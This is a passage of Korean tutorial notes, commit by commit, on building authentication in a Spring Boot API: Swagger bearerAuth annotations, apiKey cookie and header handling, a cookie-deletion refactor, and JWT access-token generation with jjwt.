`Rq.getActor`는 `Authorization` 헤더를 먼저 보고, 헤더가 없을 때만 쿠키를 봅니다(51강). 그래서 Authorize 값과 로그인 쿠키가 둘 다 있으면 **Authorize에 넣은 값이 우선**합니다.

#### 코드 상세 설명

> 줄 번호는 056 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
10  import io.swagger.v3.oas.annotations.security.SecurityRequirement;
...
22  @Tag(name = "ApiV1MemberController", description = "API 회원 컨트롤러")
23  @SecurityRequirement(name = "bearerAuth")
24  public class ApiV1MemberController {
```

- **[23]** `@SecurityRequirement(name = "bearerAuth")`: "이 API들은 `bearerAuth`라는 인증 방식을 쓴다"고 문서에 표시합니다. `name`은 055의 `@SecurityScheme(name = "bearerAuth")`와 같아야 합니다. Swagger UI는 이 표시가 있는 API를 실행할 때 Authorize에 입력한 값을 `Authorization` 헤더로 붙이고, API 옆에 자물쇠 아이콘을 보여 줍니다.
- 메서드가 아니라 **클래스에** 붙였으므로 이 컨트롤러의 모든 API에 적용됩니다. 로그인·회원가입처럼 인증이 필요 없는 API에도 붙지만, 헤더가 함께 가도 그 API들은 `getActor`를 부르지 않으므로 동작에 영향이 없습니다.

**② `ApiV1PostController.java`**

```java
10  import io.swagger.v3.oas.annotations.security.SecurityRequirement;
...
26  @Tag(name = "ApiV1PostController", description = "API 글 컨트롤러")
27  @SecurityRequirement(name = "bearerAuth")
28  public class ApiV1PostController {
```

- **[27]** 회원 컨트롤러와 같습니다. 글 작성·수정·삭제처럼 `getActor`로 인증하는 API를 Swagger UI에서 헤더 인증으로 시험할 수 있게 됩니다.

**③ `ApiV1PostCommentController.java`**

```java
11  import io.swagger.v3.oas.annotations.security.SecurityRequirement;
...
25  @Tag(name = "ApiV1PostCommentController", description = "API 댓글 컨트롤러")
26  @SecurityRequirement(name = "bearerAuth")
27  public class ApiV1PostCommentController {
```

- **[26]** 댓글 API에도 같은 설정을 붙입니다. 이것으로 `/api/v1/**`의 세 컨트롤러 모두 Authorize 값을 사용합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (25개)

## 58강: 글 쓰기에서 인증이 처리되는 시나리오 (커밋 없음)

코드는 바꾸지 않고, 지금까지 만든 인증이 **글 작성 요청 하나에서 어떤 순서로 처리되는지** 정리합니다. 강의 노트에는 제목만 있어서, 아래 흐름은 57강 시점(056 커밋)의 코드를 따라 정리한 것입니다.

**1. 클라이언트가 apiKey를 보내는 두 가지 경로**

| 클라이언트 | apiKey를 실어 보내는 곳 | 준비 과정 |
|---|---|---|
| 웹(브라우저, Swagger UI 포함) | `Cookie: apiKey=...` | 로그인 응답의 `Set-Cookie`로 브라우저가 저장, 이후 자동 전송(48~51강, 56강) |
| 앱, Postman, Swagger UI의 Authorize | `Authorization: Bearer ...` | 로그인 응답 본문의 `apiKey`를 클라이언트가 직접 보관해 헤더에 붙임(24강, 57강) |

**2. 서버의 처리 순서**

1. `POST /api/v1/posts` 요청이 `ApiV1PostController.write`로 들어옵니다. 요청 본문(`title`, `content`)은 `@Valid`로 먼저 검증됩니다.
2. `write`는 가장 먼저 `rq.getActor()`를 불러 "지금 요청한 회원이 누구인지"를 묻습니다.
3. `getActor`는 `Authorization` 헤더를 먼저 봅니다.
   - 헤더가 있는데 `Bearer `로 시작하지 않으면 `401-2` "Authorization 헤더가 Bearer 형식이 아닙니다."
   - `Bearer `로 시작하면 그 뒤의 문자열을 apiKey로 씁니다.
4. 헤더가 없으면 `apiKey` 쿠키에서 값을 꺼냅니다.
5. 두 곳 모두 없으면 `401-1` "로그인 후 이용해주세요."
6. apiKey로 회원을 찾고(`findByApiKey`), 없으면 `401-3` "API 키가 유효하지 않습니다."
7. 회원을 찾으면 그 회원(`actor`)을 작성자로 `postService.write(actor, title, content)`를 호출하고 `201-1` 응답을 돌려줍니다.

실패하면 `getActor`가 `ServiceException`을 던지고, `GlobalExceptionHandler`가 결과 코드 앞의 숫자(401)를 HTTP 상태로 내려 줍니다(11강). 글 작성 코드 쪽에서는 `rq.getActor()` 한 줄만 쓰면 되고, apiKey가 헤더로 왔는지 쿠키로 왔는지는 신경 쓰지 않아도 됩니다. 47강에서 "둘 다 받자"고 정한 설계가 이렇게 한곳(`Rq`)에 모여 있습니다.

## 59강: 쿠키 삭제 함수 리팩토링

55강에서 만든 `Rq.deleteCookie`는 `setCookie`와 거의 같은 코드를 복사한 것이었습니다(이름·`path=/`·`HttpOnly` 설정이 같고 `Max-Age=0`만 다름). 이번 강에서는 "값이 비어 있는 쿠키를 설정하라 = 그 쿠키를 지워라"로 규칙을 정해 **`setCookie` 하나가 삭제까지 처리**하게 하고, `deleteCookie`는 `setCookie(name, null)`을 부르기만 하도록 줄입니다.

이 과정에서 쿠키의 **만료 기간**을 정리합니다. 쿠키의 만료 기간은 크게 두 가지로 나뉩니다.

| 구분 | 만료 시간 지정 | 언제 사라지나 | 주로 쓰는 곳 |
|---|---|---|---|
| **세션 쿠키(Session Cookie)** | 지정하지 않음 | 브라우저가 완전히 종료되면(모든 창이 닫히면) 자동 삭제 | 자동 로그인 기능이 없는 사이트의 로그인 |
| **영구 쿠키(Persistent Cookie)** | `Max-Age`나 `Expires`로 명시 (예: `Max-Age=86400`이면 1일 뒤 만료) | 지정한 시간까지 유지, 브라우저를 껐다 켜도 남음 | 자동 로그인, 장바구니 등 오래 유지할 정보 |

지금 로그인 때 만드는 apiKey 쿠키는 `Max-Age`를 지정하지 않으므로 세션 쿠키입니다. 로그아웃 때 보내는 `Max-Age=0`은 "만료 시간이 이미 됐다"는 뜻이라 브라우저가 바로 지웁니다.

59강은 커밋 하나(057)입니다.

### 커밋 057: `Rq.deleteCookie`가 `setCookie`를 재사용하도록 리팩토링 (59강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `setCookie`가 값이 `null`이거나 비어 있으면 `Max-Age=0`을 설정하도록 변경, `deleteCookie`는 `setCookie(name, null)` 호출로 축소 |

중복 코드를 없애는 리팩토링입니다. 로그인(`setCookie("apiKey", apiKey)`)과 로그아웃(`deleteCookie("apiKey")`)이 응답하는 쿠키는 이전과 같습니다.

#### 코드 상세 설명

> 줄 번호는 057 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
62      public void setCookie(String name, String value) {
63          if (value == null) value = "";
64
65          Cookie cookie = new Cookie(name, value);
66          cookie.setPath("/");
67          cookie.setHttpOnly(true);
68
69          // 값이 없다면 해당 쿠키변수를 삭제하라는 뜻
70          if (value.isBlank()) {
71              cookie.setMaxAge(0);
72          }
73
74          resp.addCookie(cookie);
75      }
76
77      public void deleteCookie(String name) {
78          setCookie(name, null);
79      }
```

- **[63]** `null`이 들어오면 빈 문자열로 바꿉니다. 이렇게 해 두면 [70]의 `value.isBlank()`를 호출할 때 `NullPointerException`이 나지 않고, 쿠키 값도 55강과 같은 `""`가 됩니다.
- **[65~67]** 쿠키를 만들고 `path=/`, `HttpOnly`를 거는 부분은 기존 `setCookie` 그대로입니다. 이제 이 세 줄이 한 곳에만 있습니다.
- **[69~72]** 새 규칙입니다. 값이 비어 있으면(빈 문자열이나 공백뿐이면) `Max-Age=0`을 붙여 **삭제용 쿠키**로 만듭니다. 값이 있으면 `Max-Age`를 지정하지 않으므로 지금까지처럼 세션 쿠키가 됩니다.
- **[77~79]** `deleteCookie`는 "값 없이 설정하기"로 한 줄이 됩니다. 55강 `deleteCookie`가 만들던 쿠키(값 `""`, `path=/`, `HttpOnly`, `Max-Age=0`)와 결과가 같으므로 로그아웃 테스트의 검사 항목이 그대로 맞습니다.
- 쿠키 속성을 바꿀 일이 생겨도 이제 `setCookie` 한 곳만 고치면 되고, 로그인 쿠키와 삭제 쿠키의 속성이 어긋날 일이 없습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (25개)

# 3부: Access Token(JWT) (60강~89강)

## 60강: apiKey는 리프레시 토큰으로, 엑세스 토큰(JWT)을 새로 도입 (커밋 없음)

2부까지 인증은 전부 `apiKey` 하나로 했습니다. 로그인하면 apiKey를 받고, 요청마다 `Authorization` 헤더나 쿠키로 다시 보냅니다. 3부에서는 여기에 **엑세스 토큰**을 하나 더 도입합니다. 지금 쓰는 apiKey는 없애지 않고 **리프레시 토큰** 역할로 돌리고, 엑세스 토큰은 **JWT 방식**으로 만듭니다.

**엑세스 토큰**

- 서버가 클라이언트에게 발급하는 **임시 인증 정보**입니다. 주로 JWT(JSON Web Token)로 만듭니다.
- 토큰 안에 **사용자 정보**(id, username 등)와 **만료 시간**이 들어 있습니다.
- 클라이언트는 이후 요청 때 이 토큰을 `Authorization` 헤더에 넣어 보냅니다(쿠키로 보내도 됩니다. 47강에서 정한 "헤더와 쿠키 둘 다 받기"와 같은 방식입니다).
- 서버는 토큰을 **검증**해서 사용자 인증 상태를 확인합니다.
- 토큰이 만료되면 다시 발급받아야 하는데, 이때 **리프레시 토큰**을 씁니다.

**JWT**

- JSON Web Token의 줄임말로, 인터넷에서 정보를 안전하게 주고받기 위한 표준 방법입니다. 일종의 **디지털 신분증**입니다.
- 사용자가 로그인하면 서버가 JWT를 발급합니다. 토큰에는 "누구인지", "언제까지 유효한지" 같은 정보가 들어 있습니다.
- 클라이언트는 요청할 때마다 이 토큰으로 "나야!"라고 증명하고, 서버는 토큰을 확인해서 진짜 사용자인지 압니다.

**엑세스 토큰과 리프레시 토큰 비교**

| 구분 | 엑세스 토큰 | 리프레시 토큰 (우리의 apiKey) |
|---|---|---|
| 수명 | 짧음 (15분~1시간) | 김 (원하는 만큼 조절 가능) |
| 폐기 가능 여부 | 불가능 (JWT 특성상) | 가능 (서버에서 삭제) |
| 저장 위치 | 클라이언트 | 클라이언트/서버 |
| 사용 목적 | API 요청 인증 | 새 엑세스 토큰 발급 (이것으로도 API 요청 인증 가능) |
| 서버 부하 | 없음 (Stateless) | 있음 (토큰 검증에 DB 조회) |

표를 읽는 요령은 이렇습니다. apiKey는 DB의 `member` 테이블에 저장되어 있으므로, 서버가 그 값을 지우거나 바꾸면 곧바로 무효가 됩니다(폐기 가능). 대신 확인할 때마다 DB를 봐야 합니다(서버 부하). 엑세스 토큰은 서버에 저장하지 않으므로 DB 조회가 없지만, 한 번 발급하면 만료 전까지 서버가 되돌릴 방법이 없습니다. 그래서 **엑세스 토큰은 수명을 짧게** 잡고, 만료되면 **수명이 긴 리프레시 토큰(apiKey)으로 새로 받는** 식으로 두 토큰을 함께 씁니다. 왜 엑세스 토큰은 DB 조회가 필요 없는지는 61~63강에서 차례로 설명합니다.

## 61강: 지금은 인증할 때마다 회원 SELECT가 실행된다 (커밋 없음)

현재 구조를 다시 봅니다. 인증이 필요한 요청이 오면 `Rq.getActor()`가 `Authorization` 헤더나 쿠키에서 apiKey를 꺼내고(51~52강), `memberService.findByApiKey(apiKey)`로 그 apiKey를 가진 회원을 찾습니다. 즉 **인증을 위해 매 요청마다** 아래와 같은 쿼리가 실행됩니다(강의의 표기 그대로입니다. 실제 컬럼 이름은 JPA가 정합니다).

```sql
SELECT * FROM member WHERE apiKey = ?
```

글 작성, 수정, 삭제, 댓글 작성, 내 정보 조회처럼 로그인한 회원이 누구인지 알아야 하는 요청은 전부 이 SELECT를 먼저 거칩니다. 요청이 많아질수록 인증만을 위한 DB 조회도 그만큼 늘어납니다.

## 62강: apiKey 방식은 DB 조회가 꼭 필요하다 (커밋 없음)

61강의 SELECT는 apiKey 방식에서 피할 수 없습니다. apiKey는 그 자체로는 아무 의미 없는 문자열이어서, **그 값이 유효한지(실제로 어떤 회원의 apiKey인지)는 DB에 저장된 값과 맞춰 봐야만** 알 수 있기 때문입니다.

이 방식이 나쁜 것은 아닙니다. DB에서 지우거나 바꾸면 바로 무효로 만들 수 있다는 장점도 있습니다(60강 비교표의 "폐기 가능"). 다만 **매 요청마다 DB를 거치지 않아도 되는 더 좋은 방식**이 있고, 그것이 63강에서 볼 JWT 엑세스 토큰입니다.

## 63강: 엑세스 토큰은 시크릿 키로 위조 여부를 안다 (커밋 없음)

엑세스 토큰은 **서버만 아는 시크릿 키**를 바탕으로 만들어집니다. 서버는 시크릿 키만 있으면 클라이언트가 보낸 토큰이 **위조되었는지 판단**할 수 있습니다. 그래서 토큰을 **서버(메모리나 DB)에 저장해 둘 필요가 없습니다.**

**엑세스 토큰 인증이 빠른 이유**

- DB 조회가 필요 없습니다. 서버가 토큰을 직접 검증합니다.
- 시크릿 키만으로 고객이 보낸 토큰의 진위를 판단할 수 있습니다.
- 서버 메모리나 DB에 토큰을 저장할 필요가 없습니다.
- 매번 DB에 접근하지 않으므로 속도가 빠릅니다.

**위조지폐 확인에 비유하면**

| 방법 | 어떻게 확인하나 | 속도 | 우리 코드에서 |
|---|---|---|---|
| 방법 1 | 지폐의 일련번호를 한국은행 DB에서 조회 | 느림 | `apiKey` (61~62강의 SELECT) |
| 방법 2 | 위조지폐 전문가가 지폐 자체의 상태를 확인 | 빠름 | 앞으로 추가할 `accessToken` |

**JWT가 왜 필요한지 단계별로**

토큰에 회원 정보를 직접 담으면 DB를 볼 필요가 없어지지 않을까, 라는 생각에서 출발합니다.

1. **`{id: 1}`만 담은 JSON**: id만으로는 회원의 이름, 권한 같은 정보를 모르므로 결국 SELECT가 필요합니다.
2. **`{id: 1, username: "admin", name: "홍", roles: ["ADMIN"], profileImgUrl: ""}`처럼 충분히 담은 JSON**: 데이터가 충분해서 SELECT가 필요 없습니다. 그런데 **누군가 내용을 조작했는지 알 방법이 없습니다.** 클라이언트가 `id`를 2로 바꿔 보내면 서버는 그대로 믿을 수밖에 없습니다.
3. **JWT = JSON + 서명**: 2단계의 JSON에 **시크릿 키로 만든 서명**을 붙입니다(강의 표기로 `createJWT({...}, "시크릿-키")`). 내용이 한 글자라도 바뀌면 서명이 맞지 않으므로 **조작 여부를 바로 확인**할 수 있습니다. 대신 서명에 쓰는 **시크릿 키가 유출되지 않도록** 관리해야 합니다. 키가 새면 누구나 "진짜 서명"이 붙은 토큰을 만들 수 있기 때문입니다.

**서명은 "데이터가 조작되지 않았다는 증거"** 입니다. 옛날 편지에 비유하면 편지 내용이 JSON이고, 봉투에 찍는 인장이 시크릿 키로 만든 서명입니다. 인장이 온전하면 중간에 아무도 편지를 바꾸지 않았다는 뜻입니다.

## 64강: jjwt 라이브러리 추가, `AuthTokenService` 뼈대 만들기

63강까지 본 JWT를 실제로 만들 준비를 합니다. 자바에서 JWT를 만들고 검증하는 라이브러리로 **jjwt**를 추가하고, 토큰 관련 일을 맡을 서비스 `AuthTokenService`와 그 테스트 클래스 `AuthTokenServiceTest`를 만듭니다. 이번 강에서 서비스는 아직 비어 있고, 테스트는 "서비스 빈이 존재한다"만 확인합니다.

JWT를 만들려면 다음이 필요합니다. 65강부터 하나씩 코드에 등장합니다.

- **서명 키**(SecretKey): 63강의 시크릿 키입니다.
- **서명 알고리즘**(SignatureAlgorithm): 시크릿 키로 서명을 계산하는 방법입니다.
- **클레임**(Claims): 토큰에 담을 데이터입니다. 예) `{name="Paul", age=20}`
- **생성 시간**(Issued At, `iat`)
- **만료 시간**(Expiration Time, `exp`)

### 커밋 058: jjwt 의존성 추가, `AuthTokenService`와 테스트 뼈대 (64강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `build.gradle.kts` | jjwt 라이브러리 3개(`jjwt-api`, `jjwt-impl`, `jjwt-jackson`, 모두 0.13.0) 추가 |
| `src/main/java/com/back/domain/member/member/service/AuthTokenService.java` | 새 파일. 아직 아무 메서드도 없는 `@Service` 클래스 |
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | 새 파일. "`AuthTokenService` 빈이 존재한다" 테스트 `t1` |

JWT를 만들 라이브러리를 들여오고, 토큰 관련 기능이 들어갈 자리(`AuthTokenService`)와 그 테스트 클래스를 미리 만듭니다. jjwt 버전은 강의와 같은 0.13.0이며, 현재 최신입니다.

#### 코드 상세 설명

> 줄 번호는 058 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `build.gradle.kts`**

```kotlin
21  dependencies {
...
29  	runtimeOnly("com.h2database:h2")
30  	annotationProcessor("org.projectlombok:lombok")
31  	implementation("io.jsonwebtoken:jjwt-api:0.13.0")
32  	runtimeOnly("io.jsonwebtoken:jjwt-impl:0.13.0")
33  	runtimeOnly("io.jsonwebtoken:jjwt-jackson:0.13.0")
```

jjwt는 한 덩어리가 아니라 **역할별로 세 모듈**로 나뉘어 있고, 셋을 함께 넣어야 동작합니다. 먼저 Gradle의 두 설정 차이부터 봅니다.

- `implementation`: 우리 코드를 **컴파일할 때도, 실행할 때도** 클래스패스에 들어갑니다. 우리 코드가 `import`해서 직접 쓰는 라이브러리는 여기에 둡니다.
- `runtimeOnly`: **실행할 때(테스트 실행 포함)만** 클래스패스에 들어가고, 컴파일 때는 보이지 않습니다. 우리 코드가 직접 `import`하지는 않지만 실행 중에 필요한 라이브러리를 둡니다. 바로 위 **[29]** 의 H2 DB 드라이버가 같은 경우입니다. 우리 코드는 H2 클래스를 직접 쓰지 않고, 실행 시 JPA가 드라이버를 찾아 씁니다.

- **[31]** `jjwt-api`: 우리가 코드에서 직접 쓰는 **공개 API**입니다. 65강부터 쓰는 `Jwts`, `Keys`, `Claims`, `ClaimsBuilder`가 모두 이 모듈에 있습니다. `import`해서 써야 하므로 `implementation`입니다.
- **[32]** `jjwt-impl`: api의 **실제 구현**입니다. 우리 코드는 api의 인터페이스와 진입점(`Jwts.builder()` 등)만 부르고, 그 뒤에서 일하는 구현 클래스는 실행 시 api가 찾아서 씁니다. 그래서 컴파일 때는 필요 없고 `runtimeOnly`로 충분합니다. 이렇게 두면 구현 내부 클래스를 실수로 `import`해서 쓰는 일이 컴파일 단계에서 막힙니다. 우리 코드는 안정적인 api에만 의존하게 됩니다.
- **[33]** `jjwt-jackson`: JWT의 헤더와 내용(클레임)은 JSON입니다. 이 모듈은 jjwt가 그 JSON을 만들고 읽을 때 **Jackson** 라이브러리를 쓰도록 연결해 줍니다. 이것도 우리 코드가 직접 부르지 않고 jjwt가 실행 중에 찾아 쓰므로 `runtimeOnly`입니다.

**② `AuthTokenService.java`**

```java
1  package com.back.domain.member.member.service;
2
3  import org.springframework.stereotype.Service;
4
5  @Service
6  public class AuthTokenService {
7  }
```

- **[1]** `MemberService`와 같은 패키지에 둡니다. 엑세스 토큰은 회원 인증에 쓰는 것이고, 65강 노트대로 이 서비스는 `MemberService`에서만 쓸 예정입니다.
- **[5]** `@Service`: 스프링이 이 클래스를 빈으로 등록합니다. 다른 곳에서 `@Autowired`나 생성자로 주입받을 수 있게 됩니다.
- **[6~7]** 아직 메서드가 없습니다. 68강에서 `genAccessToken`이 들어옵니다.

**③ `AuthTokenServiceTest.java`**

```java
12  @SpringBootTest
13  @ActiveProfiles("test")
14  @Transactional
15  public class AuthTokenServiceTest {
16      @Autowired
17      private AuthTokenService authTokenService;
18
19      @Test
20      @DisplayName("authTokenService 서비스가 존재한다.")
21      void t1() {
22          assertThat(authTokenService).isNotNull();
23      }
24  }
```

- **[12~14]** 18강부터 써 온 컨트롤러 테스트와 같은 설정입니다. `@SpringBootTest`로 스프링 애플리케이션 전체를 띄우고, `@ActiveProfiles("test")`로 테스트용 설정(`application-test.yaml`)을 쓰며, `@Transactional`로 테스트가 끝나면 DB 변경을 되돌립니다. 다만 서비스 테스트라서 HTTP 요청을 흉내 낼 `@AutoConfigureMockMvc`는 붙이지 않았습니다.
- **[16~17]** 스프링이 만든 `AuthTokenService` 빈을 주입받습니다.
- **[22]** 빈이 제대로 주입되었는지, 즉 **[5]** 의 `@Service`가 붙어 빈으로 등록되었는지 확인합니다. 클래스가 빈으로 등록되지 않았다면 주입 단계에서 테스트가 실패합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (26개)

## 65강: jjwt로 JWT 생성 테스트

64강에서 추가한 jjwt로 **JWT를 실제로 하나 만들어 보는 테스트**를 작성합니다. 64강에서 본 재료(서명 키, 클레임, 생성 시간, 만료 시간)가 코드에서 어떻게 쓰이는지 확인하는 단계입니다.

앞으로의 설계도 정해 둡니다. `AuthTokenService`는 **`MemberService`에서만** 사용할 예정입니다. 그리고 `AuthTokenService`는 jjwt 라이브러리를 직접 쓰지 않고 **`Ut.jwt`라는 유틸리티**를 거치게 합니다. jjwt를 직접 다루는 곳은 `Ut.jwt` 한 곳뿐입니다(66강에서 만듭니다). 이번 테스트에서는 아직 jjwt를 직접 호출합니다.

**JWT는 암호화된 것이 아닙니다.** JWT를 만드는 것은 암호화가 아니라 **인코딩**입니다. Base64로 정보를 변환해 전송하기 쉬운 형태로 바꿀 뿐입니다. 편지를 봉투에 넣어도 봉투를 열면 내용이 그대로 보이듯이, JWT는 **시크릿 키가 없어도 누구나 내용을 볼 수 있습니다.** 시크릿 키는 내용을 숨기는 데가 아니라 "조작되지 않았다"를 확인하는 데(63강의 서명) 쓰입니다. 그래서 비밀번호 같은 **민감한 정보는 JWT에 넣으면 안 됩니다.** JWT는 "이 사람이 맞다"는 증명서 역할만 합니다.

테스트가 출력한 JWT는 [jwt.is](https://jwt.is/) 같은 JWT 디코딩 사이트에서 확인할 수 있습니다. JWT 칸에 생성된 토큰을, Secret 칸에 생성에 쓴 시크릿 키를 넣으면 담긴 내용이 그대로 보이고, `Valid secret`이 표시됩니다. 이는 이 JWT가 **만료되지 않았고 그 시크릿 키로 서명되었다**, 즉 조작되지 않았다는 뜻입니다.

### 커밋 059: jjwt로 JWT를 생성하는 테스트 추가 (65강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | jjwt를 직접 호출해 `{name="Paul", age=23}`을 담은 JWT를 만드는 테스트 `t2` 추가 |

운영 코드는 그대로이고 테스트만 추가합니다. jjwt의 빌더로 JWT 문자열을 만들어, 비어 있지 않은지 확인하고 콘솔에 출력합니다. 출력된 토큰을 JWT 디코딩 사이트에 넣어 보면 65강에서 말한 "누구나 내용을 볼 수 있다"를 직접 확인할 수 있습니다.

#### 코드 상세 설명

> 줄 번호는 059 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AuthTokenServiceTest.java`**

```java
 3  import io.jsonwebtoken.Jwts;
 4  import io.jsonwebtoken.security.Keys;
...
12  import javax.crypto.SecretKey;
13  import java.nio.charset.StandardCharsets;
14  import java.util.Date;
15  import java.util.Map;
...
32      @Test
33      @DisplayName("jjwt 최신 방식으로 JWT 생성, {name=\"Paul\", age=23}")
34      void t2() {
35          // 토큰 만료기간: 1년
36          long expireMillis = 1000L * 60 * 60 * 24 * 365;
37
38          byte[] keyBytes = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890".getBytes(StandardCharsets.UTF_8);
39          SecretKey secretKey = Keys.hmacShaKeyFor(keyBytes);
40
41          // 발행 시간과 만료 시간 설정
42          Date issuedAt = new Date();
43          Date expiration = new Date(issuedAt.getTime() + expireMillis);
44
45          String jwt = Jwts.builder()
46                  .claims(Map.of("name", "Paul", "age", 23)) // 내용
47                  .issuedAt(issuedAt) // 생성날짜
48                  .expiration(expiration) // 만료날짜
49                  .signWith(secretKey) // 키 서명
50                  .compact();
51
52          assertThat(jwt).isNotBlank();
53
54          System.out.println("jwt = " + jwt);
55      }
```

- **[3~4]** `Jwts`(JWT를 만드는 빌더의 시작점)와 `Keys`(서명 키를 만드는 도구)는 C058의 `jjwt-api` 모듈에 있습니다. 그래서 `jjwt-api`는 `implementation`이어야 했습니다.
- **[12]** `javax.crypto.SecretKey`: 자바 표준의 비밀 키 타입입니다. 64강의 "서명 키"가 코드에서는 이 객체입니다.
- **[36]** 만료 기간을 **밀리초**로 계산합니다. 1000(1초) × 60 × 60 × 24 × 365 = 1년입니다. `1000L`처럼 `L`을 붙여 `long`으로 계산을 시작하는 이유는, `int`끼리 곱하면 결과가 `int` 범위(약 21억)를 넘어 값이 깨지기 때문입니다. 1년은 약 315억 밀리초입니다. 실제 엑세스 토큰은 60강 비교표처럼 수명을 짧게 잡지만, 여기서는 연습용으로 길게 둡니다.
- **[38]** 시크릿 키로 쓸 문자열을 바이트 배열로 바꿉니다. 영문 소문자 26자 + 숫자 10자를 두 번 이어 붙인 72자(UTF-8로 72바이트)입니다. 63강에서 본 것처럼 실제 서비스에서는 이 값이 유출되지 않게 관리해야 합니다. 지금은 테스트 코드에 그대로 적어 둡니다.
- **[39]** `Keys.hmacShaKeyFor(keyBytes)`: 바이트 배열로 **HMAC-SHA 방식의 서명 키**를 만듭니다. HMAC-SHA는 같은 키를 가진 쪽만 같은 서명을 계산할 수 있는 방식이고, 64강의 "서명 알고리즘"에 해당합니다. 이 함수는 키가 너무 짧으면(256비트, 즉 32바이트 미만) 예외를 던집니다. 짧은 키는 추측하기 쉽기 때문입니다.
- **[42~43]** 생성 시간(`new Date()`는 지금 시각)과, 거기에 **[36]** 의 기간을 더한 만료 시간을 만듭니다.
- **[45~50]** `Jwts.builder()`로 JWT를 조립합니다. 64강의 재료가 한 줄씩 대응합니다.
  - **[46]** `.claims(...)`: 토큰에 담을 내용(클레임)입니다. `Map.of`는 값을 바꿀 수 없는 Map을 한 줄로 만드는 자바 표준 메서드입니다.
  - **[47]** `.issuedAt(...)`: 생성 시간. 토큰 안에는 `iat`라는 이름으로 들어갑니다.
  - **[48]** `.expiration(...)`: 만료 시간. `exp`라는 이름으로 들어갑니다. 이 시각이 지나면 검증할 때 만료된 토큰으로 처리됩니다.
  - **[49]** `.signWith(secretKey)`: 이 키로 서명합니다. 알고리즘을 따로 지정하지 않으면 jjwt가 키 길이에 맞는 HMAC-SHA 알고리즘을 고릅니다.
  - **[50]** `.compact()`: 조립한 내용을 **하나의 문자열**로 만듭니다. 이 문자열이 JWT입니다.
- **[52]** 만들어진 문자열이 비어 있지 않은지 확인합니다. 아직 내용까지 검증하지는 않습니다.
- **[54]** 콘솔에 JWT를 출력합니다. 출력된 문자열은 점(`.`)으로 나뉜 세 부분, 즉 **헤더(서명 알고리즘 등).내용(클레임).서명** 으로 되어 있습니다. 앞의 두 부분은 Base64로 인코딩한 JSON일 뿐이라(65강 "JWT는 암호화가 아니다"), [jwt.is](https://jwt.is/) 같은 사이트에 넣으면 `name`, `age`, `iat`, `exp`가 그대로 보입니다. Secret 칸에 **[38]** 의 문자열을 넣으면 `Valid secret`이 표시되어 이 키로 서명되었음을 확인할 수 있습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (27개)

## 66강: `Ut.jwt.toString`으로 편하게 JWT 만들기

65강의 테스트는 키 만들기, 날짜 계산, 빌더 호출을 매번 직접 해야 했습니다. 65강에서 정한 설계대로, jjwt를 직접 다루는 코드를 **유틸리티 클래스 `Ut`의 `Ut.jwt.toString(시크릿, 만료초, 내용)`** 한 곳으로 모읍니다. 이제 JWT가 필요한 곳은 이 함수만 부르면 됩니다. 테스트에는 이 함수를 쓰는 `t3`를 추가합니다.

### 커밋 060: `Ut.jwt.toString` 유틸로 JWT 생성 (66강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/standard/util/Ut.java` | 새 파일. 새 패키지 `standard.util`에 유틸 클래스 `Ut`와, JWT를 만드는 `Ut.jwt.toString(secret, expireSeconds, body)` |
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | 시크릿 키와 만료 시간을 필드(`secret`, `expireSeconds`)로 빼서 `t2`가 쓰게 하고, `Ut.jwt.toString`을 쓰는 테스트 `t3` 추가 |

65강 `t2`의 JWT 생성 과정(키 만들기, 날짜 계산, 빌더 호출)을 **함수 하나로 감쌉니다.** 이제 jjwt를 직접 다루는 운영 코드는 `Ut` 한 곳뿐이고, 다른 코드(68강의 `AuthTokenService`)는 `Ut.jwt.toString`만 부르면 됩니다.

#### 코드 상세 설명

> 줄 번호는 060 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Ut.java`**

먼저 이 클래스가 **어디에, 어떤 모양으로** 놓이는지 봅니다.

- **위치**: `com.back` 아래 패키지는 지금까지 두 갈래였습니다. `domain`(회원, 글처럼 기능별 코드)과 `global`(`Rq`, `BaseEntity`, 예외 처리처럼 이 프로젝트 전체에서 쓰는 공통 코드)입니다. 이번에 세 번째로 **`standard`** 가 생깁니다. 여기에는 회원이나 글 같은 이 프로젝트의 개념을 전혀 모르는, **어느 프로젝트에 가져가도 쓸 수 있는 범용 도구**를 둡니다. `Ut.jwt.toString`도 "시크릿, 만료 시간, 내용을 받아 JWT 문자열을 만든다"는 일만 하고, 회원은 모릅니다.
- **모양**: `Ut`(Utility의 줄임) 클래스 안에 **주제별로 `static` 중첩 클래스**를 두고, 그 안에 **`static` 메서드**를 둡니다. 지금은 `jwt` 하나뿐이지만, 이후 강의에서 같은 `Ut.jwt` 안에 `isValid`(70강), `payload`(71강) 같은 함수가 추가됩니다. 호출은 `Ut.jwt.toString(...)`처럼 **`Ut.주제.기능`** 형태로 읽힙니다.
- **빈이 아님**: `@Component`나 `@Service`가 없습니다. 상태(필드)가 없고 입력만으로 결과가 정해지는 함수들이라 객체를 만들거나 주입받을 필요가 없습니다. 어디서든 `Ut.jwt.toString(...)`으로 바로 부릅니다.

```java
 1  package com.back.standard.util;
 2
 3  import io.jsonwebtoken.Claims;
 4  import io.jsonwebtoken.ClaimsBuilder;
 5  import io.jsonwebtoken.Jwts;
 6  import io.jsonwebtoken.security.Keys;
 7
